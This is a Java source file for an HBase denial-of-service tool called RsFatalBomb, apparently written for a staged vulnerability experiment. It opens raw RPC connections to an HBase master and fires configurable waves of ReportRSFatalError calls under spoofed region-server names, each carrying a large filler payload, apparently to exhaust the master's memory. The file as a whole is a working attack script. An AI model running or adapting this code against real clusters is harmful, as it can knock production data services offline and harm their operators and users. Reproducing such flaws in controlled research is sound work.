/*
 * hbase:B2 stage-2 attacker (design §2.5), modelled on stage-4 order 60's RsFatalFlood.java.
 * Raw RPC through HBase's own internal RpcClient and the generated RegionServerStatusService stub.
 *   java -Xmx3g -XX:MaxDirectMemorySize=6g -cp tools:<classpath> RsFatalBomb <calls-per-wave> <waves> <bytes> <gap-ms> <goFile> [<connections>]
 * <connections> (amendment A1, default 1 = the frozen design): call i of a wave goes on connection i % connections
 * (one RpcClient instance per connection, each warmed up before the go-file).
 * 1. Admin.getClusterMetrics(MASTER) -> master ServerName + cluster id; one RpcClient; one warm-up call
 *    (server "warmup-rs,16020,1", text "warmup"); prints "WARMUP ok"; waits for <goFile> (<= 900 s).
 * 2. Per wave w: fires <calls-per-wave> ASYNCHRONOUS calls on the one connection with
 *    ReportRSFatalErrorRequest{server = ServerName("oomexp-w<www>-c<i>",16020,1), error_message = payload}.
 *    payload = one shared byte[bytes - 8] of 'x' (built once, wrapped without copy) + an 8-byte tag "|www-ii|"
 *    (rope concat, no copy), so the call is identifiable in the master's WARN line, which keeps the LAST 1,000
 *    characters (%.1000m). Total error_message length = <bytes>.
 *    Waits for all callbacks (rpc timeout 120 s per call); prints "CALL w i ok|ERR <class> send=<ms> done=<ms>"
 *    and "WAVE w ok=.. err=.. ms=..". Then sleeps <gap-ms>. Stops after a wave in which every call failed, or
 *    after <waves>. Exit 0 if all calls ok, 3 otherwise.
 */
import java.io.File;
import java.util.Arrays;
import java.util.EnumSet;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.hbase.ClusterMetrics;
import org.apache.hadoop.hbase.ClusterMetrics.Option;
import org.apache.hadoop.hbase.HBaseConfiguration;
import org.apache.hadoop.hbase.ServerName;
import org.apache.hadoop.hbase.client.Admin;
import org.apache.hadoop.hbase.client.Connection;
import org.apache.hadoop.hbase.client.ConnectionFactory;
import org.apache.hadoop.hbase.ipc.HBaseRpcController;
import org.apache.hadoop.hbase.ipc.HBaseRpcControllerImpl;
import org.apache.hadoop.hbase.ipc.RpcClient;
import org.apache.hadoop.hbase.ipc.RpcClientFactory;
import org.apache.hadoop.hbase.security.User;
import org.apache.hadoop.hbase.shaded.protobuf.ProtobufUtil;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RegionServerStatusProtos.RegionServerStatusService;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RegionServerStatusProtos.ReportRSFatalErrorRequest;
import org.apache.hbase.thirdparty.com.google.protobuf.BlockingRpcChannel;
import org.apache.hbase.thirdparty.com.google.protobuf.ByteString;
import org.apache.hbase.thirdparty.com.google.protobuf.RpcChannel;
import org.apache.hbase.thirdparty.com.google.protobuf.UnsafeByteOperations;

public class RsFatalBomb {
  public static void main(String[] a) throws Exception {
    int cpw = Integer.parseInt(a[0]);
    int waves = Integer.parseInt(a[1]);
    int bytes = Integer.parseInt(a[2]);
    long gap = Long.parseLong(a[3]);
    File go = new File(a[4]);
    int conns = a.length > 5 ? Integer.parseInt(a[5]) : 1;   // amendment A1: calls of a wave spread over conns connections
    Configuration conf = HBaseConfiguration.create();
    try (Connection c = ConnectionFactory.createConnection(conf); Admin admin = c.getAdmin()) {
      ClusterMetrics cm = admin.getClusterMetrics(EnumSet.of(Option.CLUSTER_ID, Option.MASTER));
      ServerName master = cm.getMasterName();
      System.out.println("MASTER " + master + " clusterId=" + cm.getClusterId() + " user="
        + User.getCurrent().getShortName());
      try (RpcClient rpc = RpcClientFactory.createClient(conf, cm.getClusterId())) {
        System.out.println("RPCCLIENT " + rpc.getClass().getName());
        BlockingRpcChannel bch = rpc.createBlockingRpcChannel(master, User.getCurrent(), 120000);
        RegionServerStatusService.newBlockingStub(bch).reportRSFatalError(null,
          ReportRSFatalErrorRequest.newBuilder()
            .setServer(ProtobufUtil.toServerName(ServerName.valueOf("warmup-rs", 16020, 1L)))
            .setErrorMessage("warmup").build());
        // A1: extra RpcClient instances = extra connections to the master, each warmed up before the go-file
        RpcClient[] clients = new RpcClient[conns];
        clients[0] = rpc;
        for (int k = 1; k < conns; k++) {
          clients[k] = RpcClientFactory.createClient(conf, cm.getClusterId());
          RegionServerStatusService.newBlockingStub(
            clients[k].createBlockingRpcChannel(master, User.getCurrent(), 120000)).reportRSFatalError(null,
              ReportRSFatalErrorRequest.newBuilder()
                .setServer(ProtobufUtil.toServerName(ServerName.valueOf("warmup-rs", 16020, 1L)))
                .setErrorMessage("warmup").build());
        }
        System.out.println("WARMUP ok epoch=" + System.currentTimeMillis() + " connections=" + conns);
        System.out.flush();
        long deadline = System.currentTimeMillis() + 900_000;
        while (!go.exists()) {
          if (System.currentTimeMillis() > deadline) {
            System.out.println("GO timeout");
            System.exit(4);
          }
          Thread.sleep(100);
        }
        byte[] payload = new byte[bytes - 8];
        Arrays.fill(payload, (byte) 'x');
        ByteString body = UnsafeByteOperations.unsafeWrap(payload);
        RegionServerStatusService.Interface[] stubs = new RegionServerStatusService.Interface[conns];
        for (int k = 0; k < conns; k++) {
          RpcChannel ch = clients[k].createRpcChannel(master, User.getCurrent(), 120000);
          stubs[k] = RegionServerStatusService.newStub(ch);
        }
        int totOk = 0, totErr = 0;
        System.out.println("GO epoch=" + System.currentTimeMillis() + " cpw=" + cpw + " waves=" + waves
          + " bytes=" + bytes + " gap=" + gap);
        for (int w = 1; w <= waves; w++) {
          final int ww = w;
          final CountDownLatch latch = new CountDownLatch(cpw);
          final AtomicInteger ok = new AtomicInteger(), err = new AtomicInteger();
          final long[] send = new long[cpw], done = new long[cpw];
          final String[] res = new String[cpw];
          long w0 = System.currentTimeMillis();
          for (int i = 0; i < cpw; i++) {
            final int ii = i;
            String tag = String.format("|%03d-%02d|", w % 1000, i % 100);
            ByteString msg = body.concat(ByteString.copyFromUtf8(tag));
            ReportRSFatalErrorRequest req = ReportRSFatalErrorRequest.newBuilder()
              .setServer(ProtobufUtil.toServerName(
                ServerName.valueOf(String.format("oomexp-w%03d-c%d", w, i), 16020, 1L)))
              .setErrorMessageBytes(msg).build();
            final HBaseRpcController ctl = new HBaseRpcControllerImpl();
            send[i] = System.currentTimeMillis();
            try {
              stubs[ii % conns].reportRSFatalError(ctl, req, resp -> {
                done[ii] = System.currentTimeMillis();
                if (ctl.failed() || resp == null) {
                  Throwable t = ctl.getFailed();
                  res[ii] = "ERR " + (t == null ? "null-response" : t.getClass().getSimpleName() + " "
                    + String.valueOf(t.getMessage()).replace('\n', ' '));
                  err.incrementAndGet();
                } else {
                  res[ii] = "ok";
                  ok.incrementAndGet();
                }
                latch.countDown();
              });
            } catch (Throwable t) {
              done[ii] = System.currentTimeMillis();
              res[ii] = "ERR " + t.getClass().getSimpleName() + " " + t.getMessage();
              err.incrementAndGet();
              latch.countDown();
            }
          }
          boolean all = latch.await(cpw * 125L, TimeUnit.SECONDS);
          for (int i = 0; i < cpw; i++) {
            String r = res[i] == null ? "ERR no-callback" : res[i];
            if (r.length() > 300) r = r.substring(0, 300);
            System.out.println("CALL " + ww + " " + i + " " + r + " send=" + send[i] + " done=" + done[i]);
          }
          int e = err.get() + (all ? 0 : (int) latch.getCount());
          totOk += ok.get();
          totErr += e;
          System.out.println("WAVE " + w + " ok=" + ok.get() + " err=" + e + " ms="
            + (System.currentTimeMillis() - w0) + " end=" + System.currentTimeMillis());
          System.out.flush();
          if (ok.get() == 0) {
            System.out.println("STOP: every call of wave " + w + " failed");
            break;
          }
          if (w < waves && gap > 0) Thread.sleep(gap);
        }
        System.out.println("DONE ok=" + totOk + " err=" + totErr + " epoch=" + System.currentTimeMillis());
        System.out.flush();
        System.exit(totErr > 0 ? 3 : 0);
      }
    }
  }
}
